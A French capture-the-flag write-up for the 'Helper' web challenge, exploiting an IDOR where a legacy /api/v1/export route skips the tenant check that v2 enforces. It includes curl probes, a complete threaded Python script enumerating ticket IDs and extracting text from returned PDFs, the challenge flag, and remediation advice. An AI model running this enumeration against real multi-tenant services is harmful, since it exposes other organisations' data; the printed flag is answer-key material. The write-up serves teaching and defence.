---
title: "HackTheWeb CTF 2026 : Helper (Web, IDOR)"
description: "Une ancienne API v1 qui saute le contrôle d'autorisation appliqué par la v2."
date: 2026-12-10 16:50:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, idor, broken-access-control]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Broken Access Control (IDOR) |
| **Difficulté** | Facile (250 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{5c7339c6a4b9288136829a42f083c43b}` |
| **Résolu par** | **0xR3v3ng3r** |

---

![Helper : aperçu](/assets/img/posts/hacktheweb/hacktheweb-helper-01-brief.svg){: .shadow .rounded-10 }


### IDOR / Broken Access Control via une API versionnée

**Présentation.** Helper est un helpdesk mutualisé : plusieurs sociétés partagent la même
application, chaque agent ne voit que les tickets de *sa* société. Je suis connecté comme agent
de **Northwind Retail**. Le briefing insiste : *« There is more than one way to open a ticket.
Look at how each one decides what you are allowed to see. »* - autrement dit, il y a plusieurs
chemins pour lire un ticket et ils ne contrôlent pas l'accès de la même manière.

**Reconnaissance.** La racine redirige vers `/tickets`, qui liste mes trois tickets :

```bash
BASE="https://<instance>.mystery-challenges.webverselabs-pro.com"
curl -s -c cj -b cj "$BASE/tickets" | grep -oE '#[0-9]+|/tickets/[a-f0-9-]+'
# #4023 /tickets/79c9662b-40d5-470f-bab2-6540e87c19a5
# #4022 /tickets/989a2f5f-...
# #4021 /tickets/ab4ee2d7-...
```

Chaque ticket s'ouvre via un **UUID** (`/tickets/<uuid>`), non devinable. Mais la page de détail
d'un ticket contient un second chemin, lui basé sur l'**ID numérique** affiché (`#4023`) :

```bash
curl -s -b cj "$BASE/tickets/79c9662b-40d5-470f-bab2-6540e87c19a5" | grep -i export
# <a href="/api/v2/export/4023">Export as PDF (API v2)</a>
```

**Analyse de la vulnérabilité.** « API **v2** » sous-entend qu'il existe une **v1**. En sondant
les deux versions sur un ID qui n'est pas le mien, le contrôle d'accès diverge :

```bash
for v in v1 v2; do
  for id in 4021 1001; do
    code=$(curl -s -o /dev/null -w "%{http_code}" -b cj "$BASE/api/$v/export/$id")
    echo "$v/$id -> $code"
  done
done
# v1/4021 -> 200   (mon ticket)
# v2/4021 -> 200
# v1/1001 -> 200   <-- ticket d'une AUTRE société, accessible !
# v2/1001 -> 403   <-- v2 refuse correctement
```

La route **`/api/v2/export/<id>`** vérifie que le ticket appartient à mon organisation (`403`
sinon). La route **`/api/v1/export/<id>`**, restée en ligne, **ne fait aucune vérification
d'autorisation** : elle renvoie le PDF de n'importe quel ticket. C'est une IDOR classique,
aggravée par un **versioning d'API** où l'ancienne version non sécurisée n'a jamais été retirée.

**Exploitation.** Les tickets sont renvoyés sous forme de PDF (flux compressés en FlateDecode).
Il faut donc énumérer les IDs sur `v1`, décompresser les flux et chercher le flag. Le ticket
contenant le flag appartient à une autre société (ID `1001`).

```python
import urllib.request, zlib, re, http.cookiejar, concurrent.futures as cf
BASE = "https://<instance>.mystery-challenges.webverselabs-pro.com"

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.open(BASE + "/tickets").read()            # établit la session d'agent

def pdf_text(pdf):
    out = b""
    for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", pdf, re.S):
        try: out += zlib.decompress(m.group(1))
        except Exception: out += m.group(1)
    return out

def fetch(i):
    try: b = op.open(f"{BASE}/api/v1/export/{i}", timeout=15).read()
    except Exception: return None
    if b[:4] != b"%PDF": return None
    m = re.search(rb"WEBVERSE\{[^}]*\}", pdf_text(b))
    return m.group(0).decode() if m else None

with cf.ThreadPoolExecutor(max_workers=30) as ex:
    for fl in ex.map(fetch, range(1, 1300)):
        if fl:
            print("FLAG:", fl); break
```

**Exploit.** Le code ci-dessus constitue l'exploit complet de ce challenge (bibliotheque standard de Python uniquement).

**Flag :** `WEBVERSE{5c7339c6a4b9288136829a42f083c43b}`

**Logique de la faille.** La racine du problème n'est pas l'ID numérique en lui-même mais
l'absence de contrôle d'autorisation *au niveau de l'objet* sur l'un des chemins d'accès. L'appli
a été correctement sécurisée sur la route UUID et sur l'API v2, mais l'API v1 - probablement
l'implémentation historique - se contente de `SELECT ... FROM tickets WHERE id = ?` sans jamais
confronter l'organisation du ticket à celle de l'agent connecté. C'est l'illustration parfaite de
pourquoi l'IDOR domine l'OWASP Top 10 : il suffit d'**un seul** endpoint oublié pour que toute la
segmentation multi-tenant tombe, et les anciennes versions d'API sont exactement le genre de
surface qu'on oublie de re-tester après avoir « corrigé » le endpoint principal.

**Remédiation.** Le contrôle d'accès doit être appliqué côté serveur, sur *chaque* route et
*chaque* objet, au moment de l'accès : la requête doit toujours inclure le tenant
(`WHERE id = ? AND org_id = ?`) et renvoyer `404/403` si rien ne correspond. Idéalement on
centralise ce contrôle dans une couche d'autorisation unique (middleware, décorateur, data-loader
« scopé » à l'org) traversée par *tous* les chemins, de sorte qu'un nouveau endpoint ou une
ancienne version ne puisse pas y échapper. Les versions d'API dépréciées et non maintenues doivent
être retirées ou passées derrière la même garde que la version courante ; des identifiants opaques
(UUID) limitent l'énumération mais ne remplacent jamais la vérification d'autorisation.


![Helper : exécution](/assets/img/posts/hacktheweb/hacktheweb-helper-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **0xR3v3ng3r***
